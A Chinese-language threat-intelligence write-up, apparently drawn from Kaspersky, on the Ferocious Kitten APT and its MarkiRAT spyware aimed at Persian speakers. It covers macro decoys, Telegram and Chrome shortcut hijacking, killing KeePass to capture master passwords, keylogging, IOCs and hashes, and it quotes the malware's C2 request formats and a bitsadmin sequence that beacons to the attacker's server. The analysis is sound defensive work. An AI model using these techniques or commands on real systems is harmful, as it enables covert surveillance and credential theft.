# [APT] Ferocious Kitten投递波斯语社会议题Word诱饵画面诱导点击启用内容植入MarkiRAT监控案

* **攻击类型**：APT 长期定向监控与间谍窃密（带宏 Word 社会议题诱饵 + RTLO 伪装可执行程序 + 常用软件启动项劫持）
* **活跃时间与地区**：至少自 2015 年起持续活跃至 2021 年（涉案带宏文档于 2020 年 7 月与 2021 年 3 月上传至 VirusTotal；早期 PE 样本与 PDB 编译记录可追溯至 2015 年及 2017–2018 年） · 伊朗境内使用波斯语的特定人群（样本键盘记录器显式校验系统语言 ID `0x0429` 即波斯语）
* **涉事软件与样本**：
  * **恶意家族**：`MarkiRAT`（内部 PDB 工程名：`mklg`、`mfcmklg.pdb`、`mklgtelegram.pdb`、`mklgchrome.pdb`、`mklgsecondary.pdb`、`mfcdownl.pdb`，疑似为 `Mark KeyLogGer` 缩写；部分 2017 年样本 PDB 路径含开发者姓名 `D:\ghabli\Projects\mklgtelegram\Release\mklgtelegram.pdb`）
  * **伪装载体与被劫持合法软件**：
    * 武器化 Word 文档：`همبستگی عاشقانه با عاشقان آزادی2.doc`（波斯语直译：《Romantic Solidarity With Lovers of Freedom2.doc》，即《与自由爱好者浪漫团结 2.doc》）
    * 伪装与木马化工具：带 RTLO（从右向左覆盖）伪装为 `.jpg` / `.mp4` 的可执行文件、含后门的开源翻墙工具 `Psiphon`、通过 Facebook 页面诱导下载的压缩包 `cports.rar`（内含 `cports.exe`）
    * 劫持启动链应用：`Telegram Desktop`（伪造/替换快捷方式指向 `data.exe` 并保留 Telegram 图标）、`Google Chrome`（下载 `chrome.txt` 并篡改快捷方式）、专杀目标 `KeePass` 密码管理器
  * **C2 与仿冒域名**：`updatei[.]com`（曾用于指向 Android 载荷 `hxxp://updatei[.]com/ddd/classes.dex`、`hxxp://updatei[.]com/hr.apk` 及 `/fff/`、`/fil/` 等 3 字母路径，并关联伊朗境内托管商 Pardaz IT、Farasat IT Group）、`microsoft.com-view[.]space`、`aparat.com-view[.]space`（仿冒伊朗视频网站 Aparat）、`khabarfarsi.com-view[.]org`（仿冒伊朗新闻网站 KhabarFarsi）
  * **本机落地路径与互斥量**：互斥量 `Global\{2194ABA1-BFFA-4e6b-8C26-D1BB20190312}`；工作目录 `%PUBLIC%\Appdata\Windows`；释放载体 `%PUBLIC%\update.exe`、启动项拷贝 `svehost.exe`、日志 `nfo`、截图 `scr.jpg`、BITS 缓存 `%PUBLIC%\AppData\Libs\p.b`
  * **样本哈希（报告披露全量 18 组关联样本 SHA-256 / MD5）**：
    * `E7986CD2D31EDD7CCB872DC1F0F745BE6A483676CE0291F3C88B94B0E2306EA0` (MD5: `5B4B42A8A730FAE1B786326F27613DA4`)
    * `2E8288C4603A04281127055B749E246ABFD7F6B0F261BFF96A47959DCAE4EE39` (MD5: `91EBDE892ED57F19C0CBAB98D04648CE`)
    * `BA300A293CC4BC39DD9D40A3C53ECE51AC80AF053175361D83D6ECB8735C45AF` (MD5: `7C83EC6D8459AC989669899071F41AE1`)
    * `7699C50E8FED564B83FB0996E700FE51900E4F67CEC4E669ED431E6A6F120865` (MD5: `B2FE8C3BA2B9639F34C1727D50C4918D`)
    * `EC7196E98B7990B69ED58F49E5A87D1FDA8BF81EB5CD7EEB9176F6E96A754403` (MD5: `4F1C9411739F7D3E5E418D4CD264E9A3`)
    * `FA9C0E0CB88B34D51DEB257639314CF54CB11F9867A27579521681A2E17DA4C4` (MD5: `698201F289110A6DCFF75407AB02E917`)
    * `489B895AD66F13C2A4FFEB218E735CACE2B23D36FA55CD07B7EDB4FBC03048CB` (MD5: `61DA1A5FA3D0D4E69A9EA6AF53A91E45`)
    * `AB3E9F65C60C1760AFC99629CAEE7FAB8DBA117A16A7F9F843EC43617E824B0D` (MD5: `254A065A2C9CF8FF6BDD98EC120B3222`)
    * `54BD9FE21289FAC0D48CC388AA35ECDC854D8C81865564DCB21FC1D73D22B86B` (MD5: `6747E3953775FB226DA0723A94490FDB`)
    * `3A4EF9B7BD7F61C75501262E8B9E31F9E9BC3A841D5DE33DCDEB8AAA65E95F76` (MD5: `D22D9CE61E6AEA72AA9A8A233530DB43`)
    * `274BEB57AE19CBC5C2027E08CB2B718DEA7ED1ACB21BD329D5ABA33231FB699D` (MD5: `F9509755C5781F87788FFDF9EFAD075D`)
    * `B71C87AD8A0D179FC317656B339A57F2775B773C0FC54EA2B0B8D171B7AF7A8A` (MD5: `CE5A7612892F27299362AE0569507E04`)
    * `A7C25D943F8B8689B4A55771349DD7B746FEC094E5CC3F693C90801560A1808C` (MD5: `B0632B202EB5D204DF112E1B5BAC3F21`)
    * `405DEB3A129DF7B56357966B723A14C0AA9BC3615E2A20FCCD7D2B5A8CEAB30D` (MD5: `3D6D731F03A0FCF4DB9506FF9BDB7231`)
    * `636FEE51245685DE8F85D2D8AF1DD1351267DBB9F9E571685A76D3894ED931DA` (MD5: `1FE34D84A058156296E86888DDD5CAC9`)
    * `1E21645147AA4EAC33495AA1713FFA30DEF0758F810CA944580A14BE2828643D` (MD5: `C888F680B9BC3AABF0EC1CDD312436B5`)
    * `D723B7C150427A83D8A08DC613F68675690FA0F5B10287B078F7E8D50D1A363F` (MD5: `8187B9A9AF3EB78EE3B1190BB1DB967E`)
    * `3C94EBA2E2B73B2D2230A62E4513F457933D4668221992C71C847B79BA12F352` (MD5: `E43E11B074FA7B071DEC9BC294E0F95C`)

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：社会议题定向投饵与多途径传播

* **行为序列与强迫交互**：
  1. 攻击者以伊朗境内波斯语民众及特定政治/社会运动关注者为目标，自 2015 年起通过多种载体投递诱饵：
     - **武器化 Word 文档路线（2020–2021 年发现）**：分发冠以敏感政治声援标题的 `.doc` 文档，例如 `همبستگی عاشقانه با عاشقان آزادی2.doc`（《与自由爱好者浪漫团结 2.doc》）。
     - **RTLO 伪装可执行程序路线（可追溯至 2015 年）**：利用 Unicode 从右向左覆盖（Right-to-Left Override）控制字符翻转文件名顺序，将真实 `.exe` 可执行文件伪装成 `.jpg` 图片或 `.mp4` 视频。
     - **社交媒体与工具捆绑路线**：早在 2015 年 3 月即在波斯语 Facebook 页面「Iranian Association of Combatant Programmers」发帖引流至 `updatei[.]com` 下载 `cports.rar`（声称内含 `cports.exe`）；此外还向目标分发植入后门的开源翻墙软件 `Psiphon` 安装包。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼文档文件名】**
> * `"همبستگی عاشقانه با عاشقان آزادی2.doc"`（波斯语，直译：《与自由爱好者浪漫团结 2.doc》）
>
> **【社交平台引流帖文（Facebook 页面）】**
> * 原文以波斯语发布于 `"Iranian Association of Combatant Programmers"`（伊朗战斗程序员协会）页面，提供指向恶意域名 `updatei[.]com` 的压缩包 `"cports.rar"` 下载链接，声称内含 `"cports.exe"` 工具。

#### 阶段 2：界面诱导点击「启用内容」与掩护画面展示

* **行为序列与强迫交互**：
  1. 当受害者打开武器化 Word 文档后，文档首页展示一条特制的奇特诱骗提示画面，专门诱导受害者点击 Word 顶部黄色安全栏中的「启用内容（Enable Content）」按钮以激活宏。
  2. 一旦受害者点击「启用内容」，宏脚本在后台释放载荷的同时，在前台显示反抗伊朗现行体制的声明全文，让受害者误以为文档确实是一份政治囚犯联署声明，从而消除戒心。
  3. 若受害者运行的是 RTLO 伪装的可执行诱饵，程序运行瞬间同样会弹出抗议伊朗中央银行及政府机构的示威图片或抵抗阵营视频作为视觉掩护。
* **真实诱骗原话 / 界面文案**：

> **【文档内嵌诱骗提示与宏激活后展示的反体制联署声明（波斯语原文译文）】**
> * 原文转述启宏诱饵机制：`"contains malicious macros that are accompanied by an odd decoy message attempting to convince the victim to enable its content"`（内含恶意宏，并附有一条试图说服受害者启用文档内容的诱导提示消息）。
> * 启用内容后展示的掩护声明正文（报告由波斯语直译为英文）：`"I am Hussein Jafari / I was a prisoner of the regime during 1363-64. / Add my name to the prisoners' statement of Iraj Mesdaghi about the bloodthirsty mercenary. / Please use the nickname Jafar for my own safety and my family. / Hussein Jafari / July 1399"`（我叫侯赛因·贾法里，我曾是 1363–64 年间该政权的囚犯。请把我的名字加入伊拉吉·梅斯达吉关于那名嗜血雇佣兵的囚犯声明中。为了我和家人的安全，请使用化名“贾法尔”。侯赛因·贾法里，1399 年 7 月）。

#### 阶段 3：宏释放落地与 Telegram / Chrome 启动项劫持持久化

* **行为序列与强迫交互**：
  1. 恶意 VBA 宏将内嵌的十六进制编码可执行程序解码写入 `%PUBLIC%` 目录下的 `update.exe`，随后复制至 Windows「启动（Startup）」目录并伪装命名为 `svehost.exe`，确保开机自动启动。
  2. **Telegram 劫持变种**：枚举磁盘寻找 Telegram Desktop 内部目录 `tdata` 下的核心程序，在同目录释放自身副本并保留 Telegram 原生应用图标，随后篡改桌面上启动 Telegram 的快捷方式目标路径；当用户后续双击打开 Telegram 时，快捷方式先触发恶意载体 `data.exe` 并由其并行拉起真正的 Telegram 程序，用户界面无明显异常。
  3. **Chrome 劫持变种**：由第一阶段模块 `mklgsecondary` 通过系统 `BITS` 服务从 C2 下载 `chrome.txt`（内部 PDB 为 `mklgchrome.pdb`），以同样手法篡改 Chrome 浏览器快捷方式，使每次启动浏览器均同步触发 MarkiRAT。
  4. **独立下载器变种**：`mfcdownl.pdb` 变种校验命令行参数（不足 3 个参数即退出），通过 WinHttp API 从硬编码域名 `microsoft.com-view[.]space` 拉取载荷，按当前系统时间生成数字文件名 `<numeric_value>.exe` 存入 `%PUBLIC%` 并通过 `CreateProcessW` 拉起。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：精准杀软探测、强杀密码管理器与波斯语键盘窃听

* **行为序列与强迫交互**：
  1. `MarkiRAT` 初始化创建互斥量 `Global\{2194ABA1-BFFA-4e6b-8C26-D1BB20190312}`，并在 `%PUBLIC%\Appdata\Windows` 建立工作目录，写入带 `<mark>` HTML 标签的初始化日志 `nfo`。
  2. 遍历进程探测卡巴斯基与 Bitdefender（分别映射参数 `k=1` 与 `k=3`）并通过 `GET hxxp://C2/ech/client.php?u=[computername]_[username]&k=[AV_value]` 上报，随后通过 POST 请求至 `/i.php` 完成上线注册（等待服务端返回 `3LOK01233LOK0`），并额外调用 `bitsadmin` 创建名为 `pdj` 的高优先级任务回连 `/i.php` 以穿透代理获取受害者真实 IP。
  3. 在启动键盘记录线程前，**主动查杀正在运行的 `KeePass` 密码管理器进程**，借此强迫受害者重新打开 KeePass 并手动键入主密码，从而完整捕获密码输入。
  4. 键盘记录器调用 `GetKeyboardLayout` 校验当前键盘布局句柄低位双字是否匹配波斯语语言 ID（`0x0429`），将按键记录、剪贴板内容写入 `nfo` 并定时截取桌面画面保存为 `scr.jpg` 上传至 C2；同时轮询 `/ech/echo.php?req=rr&u=...` 接收 JSON 指令集窃取 `.rtf`、`.doc/.docx`、`.xls/.xlsx`、`.ppt/.pptx`、`.pdf`、`.gpg`、`.pkr`、`.kdbx`、`.key`、`.jpg` 等办公文档、加密密钥与密码库文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **上线注册、安全软件探测与 BITS 穿透指令**：
  ```text
  hxxp://C2/ech/client.php?u=[computername]_[username]&k=[AV_value]
  POST hxxp://[C2 address]/i.php?u=[computername]_[username]&i=[IP address]
  p=<br><b>Windows Title1</b><br><br><b>Windows Title2</b><br>
  ```
  ```bat
  bitsadmin /cancel pdj
  bitsadmin /create pdj
  bitsadmin /SetPriority pdj HIGH
  bitsadmin /addfile pdj "hxxp://[C2 address]/i.php?u=[computername]-[username]&i=[proxy ip]" %PUBLIC%\AppData\Libs\p.b
  bitsadmin /resume pdj
  ```
* **本地日志标签特征与 C2 指令集（基于 JsonCPP 解析）**：
  - 日志格式：`<br><mark>Hello: Fri Mar  5 18:56:27 2021</mark><br><mark>C:\Users\[username]\AppData\Local\Temp\sample.exe</mark>`（家族名 `MarkiRAT` 源于该 `<mark>` 标签）。
  - 核心指令轮询接口：`GET hxxp://[C2 address]/ech/echo.php?req=rr&u=[computername]_[username]`；文件目录清单回传 `hxxp://[C2]/ech/rite.php`；文件与截图 `scr.jpg` 上传 `hxxps://[C2]/up/uploadx.php?=u=[computername]_[username]`。
  - 支持命令：`delay`、`uploadsf`、`uploads`、`upload`、`smart dir`、`smart upload`（遍历 Desktop、Documents、Pictures、Downloads、ViberPC、Skype、Telegram 及其他盘符）、`smart fulldir`、`runinhome`、`download`，未匹配命令交由 `ShellExecuteW` 执行 `cmd.exe /c`。
* **编译器演进与反分析特征**：
  - 2015 年至 2018 年 2 月使用 Visual Studio 2013/2015 编译；2018 年 2 月起迁至 Visual Studio 2017 并将核心逻辑嵌入 MFC `CWnd` 与 `CDialog` 类（PDB 更名为 `mfcmklg.pdb` 与 `mfcdownl.pdb`）以干扰静态分析。
  - 下载器模块函数开头硬编码阿拉伯语《古兰经》经文（大意为「我们在他们前面设置障碍，在他们后面也设置障碍，将他们遮蔽使他们看不见」），用于宗教心理庇护祈福。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Ferocious Kitten: 6 years of covert surveillance in Iran - Kaspersky Securelist](https://securelist.com/ferocious-kitten-6-years-of-covert-surveillance-in-iran/102806)
